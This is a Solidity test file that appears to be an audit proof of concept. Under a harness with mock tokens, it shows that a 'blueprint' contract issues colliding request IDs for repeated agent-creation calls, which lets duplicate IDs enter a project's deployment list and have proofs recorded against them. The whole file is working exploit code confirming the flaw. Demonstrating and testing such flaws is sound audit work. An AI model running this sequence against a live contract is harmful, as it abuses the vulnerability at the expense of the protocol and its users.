// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_205_L11_r1 is ExhibitHarness {
    address private constant USER = address(0xB0B);
    address private constant WORKER = address(0xCAFE);

    function _setupZeroCostPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);

        mockToken.mint(USER, 1e18);
        vm.prank(USER);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _firstRequest() private returns (bytes32) {
        vm.prank(USER);
        return blueprint.createAgentWithToken(
            projectId,
            "proposal",
            address(0),
            "url1",
            address(mockToken)
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _setupZeroCostPayment();

        bytes32 req1 = _firstRequest();

        bool secondOk;
        bytes32 req2;

        vm.prank(USER);
        try blueprint.createAgentWithToken(
            projectId,
            "proposal",
            address(0),
            "url2",
            address(mockToken)
        ) returns (bytes32 id) {
            secondOk = true;
            req2 = id;
        } catch {
            secondOk = false;
        }

        assertTrue(secondOk, "duplicate request reverted");
        assertEq(req2, req1, "requestID did not collide");

        (, , bytes32[] memory ids) = blueprint.getProjectInfo(projectId);
        assertEq(ids.length, 2, "deployment list length");
        assertEq(ids[0], ids[1], "duplicate request id in list");

        vm.prank(WORKER);
        blueprint.submitDeploymentRequest(projectId, req1);

        vm.prank(WORKER);
        blueprint.submitProofOfDeployment(projectId, req1, "proof");

        assertEq(blueprint.getDeploymentProof(req1), "proof", "proof not stored");
    }
}
